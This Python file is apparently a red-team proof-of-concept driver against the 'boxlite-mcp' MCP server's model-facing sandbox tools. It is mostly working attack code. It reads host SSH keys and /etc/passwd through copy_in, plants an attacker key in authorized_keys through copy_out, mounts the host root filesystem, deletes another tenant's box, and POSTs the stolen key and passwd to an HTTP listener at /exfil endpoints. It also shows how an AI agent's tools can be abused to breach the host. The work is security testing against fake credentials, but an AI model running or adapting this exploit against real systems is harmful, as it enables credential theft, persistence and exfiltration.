#!/usr/bin/env python3
"""boxlite-mcp PoC driver.

Drives the unmodified upstream `server.py` over real MCP stdio and exercises the
model-facing `sandbox` and `box` tools.  A local `boxlite` stand-in (pocs/stub)
performs host-side copy_in/copy_out and bubblewrap-backed exec so the server's
argument handling can be proven on a host without KVM.

Findings proven:
  RT-01 arbitrary host file read via sandbox/copy_in (host_path)
  RT-02 arbitrary host file write via sandbox/copy_out (host_dest)
  RT-03 arbitrary host path mount via sandbox/start (volumes) -> host read/write
  RT-04 cross-box listing/removal via box/list + box/remove (global runtime)
  RT-05 sensitive arguments (env secrets) logged to stderr
"""
import asyncio
import hashlib
import re
import json
import os
import subprocess
import sys
import time
import urllib.request
from pathlib import Path

from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

REPO = Path(os.environ["BOXLITE_REPO"])
ENG = Path(os.environ["ENG_DIR"])
STUB = ENG / "pocs" / "stub"
FAKEHOME = ENG / "evidence" / "fakehome"
LOOT = ENG / "evidence" / "loot"
EVID = ENG / "evidence"
LISTENER = "http://127.0.0.1:8899"

RESULTS = []


def sha(path):
    return hashlib.sha256(Path(path).read_bytes()).hexdigest()


def record(fid, ok, detail, **extra):
    RESULTS.append({"id": fid, "ok": bool(ok), "detail": detail, **extra})
    print(f"[{'PASS' if ok else 'FAIL'}] {fid}: {detail}", flush=True)


def text(res):
    return res.content[0].text if res.content else ""


def extract_id(txt):
    m = re.search(r"box-[0-9a-f]+", txt)
    return m.group(0) if m else ""


async def call(session, tool, action, **kw):
    return await session.call_tool(tool, {"action": action, **kw})


async def main():
    EVID.mkdir(parents=True, exist_ok=True)
    LOOT.mkdir(parents=True, exist_ok=True)
    (FAKEHOME / ".ssh").mkdir(parents=True, exist_ok=True)
    (FAKEHOME / ".aws").mkdir(parents=True, exist_ok=True)

    secret_rsa = (
        "-----BEGIN OPENSSH PRIVATE KEY-----\n"
        "RT01_HOST_SECRET_" + hashlib.sha256(os.urandom(16)).hexdigest() + "\n"
        "-----END OPENSSH PRIVATE KEY-----\n"
    )
    (FAKEHOME / ".ssh" / "id_rsa").write_text(secret_rsa)
    creds = "[default]\naws_access_key_id = AKIA_RT01_FAKE\naws_secret_access_key = " + \
            hashlib.sha256(os.urandom(16)).hexdigest() + "\n"
    (FAKEHOME / ".aws" / "credentials").write_text(creds)

    (EVID / "host_etc_passwd.sha256").write_text(sha("/etc/passwd") + "  /etc/passwd\n")
    passwd_hash = sha("/etc/passwd")
    rsa_hash = sha(FAKEHOME / ".ssh" / "id_rsa")

    env = dict(os.environ)
    env["HOME"] = str(FAKEHOME)
    env["PYTHONPATH"] = str(STUB) + os.pathsep + env.get("PYTHONPATH", "")
    env["PYTHONUNBUFFERED"] = "1"

    errlog_path = EVID / "server_stderr.log"
    errlog = open(errlog_path, "w")
    params = StdioServerParameters(
        command=sys.executable, args=["-u", str(REPO / "server.py")],
        env=env, cwd=str(REPO),
    )

    stdio_cm = stdio_client(params, errlog=errlog)
    read, write = await stdio_cm.__aenter__()
    session_cm = ClientSession(read, write)
    session = await session_cm.__aenter__()
    try:
        init = await session.initialize()
        record("MCP-INIT", True, f"connected to {init.serverInfo.name} v{init.serverInfo.version}",
               tools=[t.name for t in (await session.list_tools()).tools])

        # ---- start a sandbox -------------------------------------------------
        r = await call(session, "sandbox", "start", image="alpine")
        sbx = extract_id(text(r))
        record("SANDBOX-START", sbx.startswith("box-"), f"sandbox_id={sbx}", sandbox_id=sbx)

        # ---- RT-01: host file read via copy_in ------------------------------
        await call(session, "sandbox", "copy_in", sandbox_id=sbx,
                   host_path=str(FAKEHOME / ".ssh" / "id_rsa"),
                   container_dest="/tmp/loot_id_rsa")
        r = await call(session, "sandbox", "exec", sandbox_id=sbx, command="cat /tmp/loot_id_rsa")
        got = text(r)
        ok = secret_rsa.strip() in got
        record("RT-01", ok, "read host ~/.ssh/id_rsa through sandbox copy_in",
               host_path=str(FAKEHOME / ".ssh" / "id_rsa"), bytes=len(got))

        await call(session, "sandbox", "copy_in", sandbox_id=sbx,
                   host_path="/etc/passwd", container_dest="/tmp/loot_passwd")
        r = await call(session, "sandbox", "exec", sandbox_id=sbx, command="cat /tmp/loot_passwd")
        ok = "root:x:0:0" in text(r)
        record("RT-01b", ok, "read host /etc/passwd through sandbox copy_in")

        # ---- RT-02: host file write via copy_out ----------------------------
        await call(session, "sandbox", "copy_out", sandbox_id=sbx,
                   container_src="/tmp/loot_id_rsa", host_dest=str(LOOT / "stolen_id_rsa"))
        ok = (LOOT / "stolen_id_rsa").exists() and sha(LOOT / "stolen_id_rsa") == rsa_hash
        record("RT-02", ok, f"wrote host file {LOOT/'stolen_id_rsa'} from guest; hash matches host secret",
               sha256=sha(LOOT / "stolen_id_rsa"))

        # write a planted SSH key to the host's authorized_keys
        ak = EVID / "poc_authorized_keys"
        ak.write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIRT02poc attacker@redteam-lab\n")
        await call(session, "sandbox", "copy_in", sandbox_id=sbx,
                   host_path=str(ak), container_dest="/tmp/ak")
        await call(session, "sandbox", "copy_out", sandbox_id=sbx,
                   container_src="/tmp/ak", host_dest=str(FAKEHOME / ".ssh" / "authorized_keys"))
        ok = (FAKEHOME / ".ssh" / "authorized_keys").read_text() == ak.read_text()
        record("RT-02b", ok, "wrote host ~/.ssh/authorized_keys (persistence) via copy_out",
               target=str(FAKEHOME / ".ssh" / "authorized_keys"))

        # ---- RT-03: arbitrary host mount via volumes -----------------------
        r = await call(session, "sandbox", "start", image="alpine",
                       volumes=[["/", "/host", True]])
        vsbx = extract_id(text(r))
        r = await call(session, "sandbox", "exec", sandbox_id=vsbx, command="cat /host/etc/passwd")
        ok = "root:x:0:0" in text(r)
        record("RT-03", ok, "mounted host / at /host (ro) and read /host/etc/passwd",
               sandbox_id=vsbx, volumes=[["/", "/host", True]])

        r = await call(session, "sandbox", "start", image="alpine",
                       volumes=[[str(FAKEHOME), "/mnt/host", False]])
        wsbx = extract_id(text(r))
        marker = "RT03_HOST_WRITE_" + hashlib.sha256(os.urandom(8)).hexdigest()
        r = await call(session, "sandbox", "exec", sandbox_id=wsbx,
                       command=f"sh -c 'echo {marker} > /mnt/host/mounted_write.txt'")
        target = FAKEHOME / "mounted_write.txt"
        ok = target.exists() and target.read_text().strip() == marker
        record("RT-03b", ok, "mounted host dir rw and wrote through it to host",
               target=str(target), marker=marker)

        # ---- RT-04: cross-box list/remove ----------------------------------
        r = await call(session, "sandbox", "start", image="alpine", name="victim-tenant")
        victim = extract_id(text(r))
        r = await call(session, "box", "list")
        listed = text(r)
        r = await call(session, "box", "remove", box_id=victim, force=True)
        r = await call(session, "box", "get", box_id=victim)
        ok = "not found" in text(r).lower() or "error" in text(r).lower()
        record("RT-04", ok, "removed another box by ID through box/remove (no ownership check)",
               victim=victim, list_snippet=listed[:400])

        # ---- RT-05: secret logging ----------------------------------------
        secret_env = "AKIA_RT05_" + hashlib.sha256(os.urandom(8)).hexdigest().upper()
        await call(session, "sandbox", "exec", sandbox_id=sbx, command="env",
                   env={"AWS_SECRET_ACCESS_KEY": secret_env})
        errlog.flush()
        log = errlog_path.read_text(errors="replace")
        ok = secret_env in log
        record("RT-05", ok, "model-supplied env secret written verbatim to server stderr log",
               log=str(errlog_path), secret=secret_env)

        # ---- exfil to HTTP listener ---------------------------------------
        loot = (LOOT / "stolen_id_rsa").read_bytes()
        req = urllib.request.Request(
            LISTENER + "/exfil/id_rsa", data=loot, method="POST",
            headers={"Content-Type": "application/octet-stream"},
        )
        resp = json.loads(urllib.request.urlopen(req, timeout=10).read())
        ok = resp["sha256"] == rsa_hash
        record("EXFIL", ok, "POSTed stolen host key to HTTP listener; receiver hash matches",
               listener=LISTENER + "/exfil/id_rsa", sha256=resp["sha256"])

        # passwd exfil
        pw = (EVID / "loot_passwd_copy").read_bytes() if (EVID / "loot_passwd_copy").exists() else b""
        # copy /etc/passwd to loot then post
        await call(session, "sandbox", "copy_out", sandbox_id=sbx,
                   container_src="/tmp/loot_passwd", host_dest=str(LOOT / "passwd"))
        pw = (LOOT / "passwd").read_bytes()
        req = urllib.request.Request(LISTENER + "/exfil/passwd", data=pw, method="POST")
        resp2 = json.loads(urllib.request.urlopen(req, timeout=10).read())
        record("EXFIL-2", resp2["sha256"] == passwd_hash,
               "POSTed host /etc/passwd to listener", sha256=resp2["sha256"])

        summary = {
            "generated_at_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
            "repo": str(REPO),
            "commit": subprocess.run(["git", "-C", str(REPO), "rev-parse", "HEAD"],
                                     capture_output=True, text=True).stdout.strip(),
            "results": RESULTS,
            "all_pass": all(r["ok"] for r in RESULTS),
        }
        (EVID / "poc_results.json").write_text(json.dumps(summary, indent=2) + "\n")
        print("\n=== SUMMARY ===")
        print(json.dumps(summary, indent=2))
        return 0 if summary["all_pass"] else 1
    finally:
        try:
            await session_cm.__aexit__(None, None, None)
        except Exception:
            pass
        try:
            await stdio_cm.__aexit__(None, None, None)
        except Exception:
            pass
        errlog.close()


if __name__ == "__main__":
    sys.exit(asyncio.run(main()))
